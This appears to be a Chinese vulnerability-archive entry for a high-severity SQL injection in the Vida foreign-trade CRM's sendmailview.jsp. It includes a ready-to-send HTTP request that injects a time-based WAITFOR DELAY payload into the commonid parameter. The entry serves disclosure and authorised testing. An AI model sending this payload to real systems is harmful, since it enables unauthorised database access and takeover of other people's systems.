---
title: 维达外贸客户关系管理系统 sendmailview.jsp存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 维达外贸客户关系管理系统
published: '2025-07-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9721.html
biupoc_url: https://poc.biu.life/ti/ZZvnseXewBGZqWWpDdjR7EuiaXdEhVftM3A-W-Oez_UpvJA405aeRli1LuzMTA8gvKmghb1okpqDbkK3VB5kJLGmze4ghCAtAw2tJ2dd1qkSsQ1l9COQQkKwOZjoTie4XctqC5c
references:
- https://ddpoc.com/DVB-2025-9721.html
- https://cn-sec.com/archives/4288393.html
- https://cn-sec.com/archives/4019236.html
- https://github.com/kk12-30/2025hvv
- https://ddpoc.com/news.html
- https://cn-sec.com/archives/4291560.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 维达外贸客户关系管理系统 sendmailview.jsp存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZZvnseXewBGZqWWpDdjR7EuiaXdEhVftM3A-W-Oez_UpvJA405aeRli1LuzMTA8gvKmghb1okpqDbkK3VB5kJLGmze4ghCAtAw2tJ2dd1qkSsQ1l9COQQkKwOZjoTie4XctqC5c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：维达外贸客户关系管理系统
- **收录日期**：2025-07-23
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统 sendmailview.jsp 存在SQL注入漏洞，攻击者可以利用该漏洞获取数据库敏感信息，进而控制整个系统。

## PoC

```http
GET /wap/common/sendmailview.jsp?commonid=1';WAITFOR+DELAY+'0:0:4'-- HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36 Edg/[REDACTED]
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统-sendmailview-jsp存在sql注入漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统-sendmailview-jsp存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9721.html
- https://ddpoc.com/DVB-2025-9721.html
- https://cn-sec.com/archives/4288393.html
- https://cn-sec.com/archives/4019236.html
- https://github.com/kk12-30/2025hvv
- https://ddpoc.com/news.html
- https://cn-sec.com/archives/4291560.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
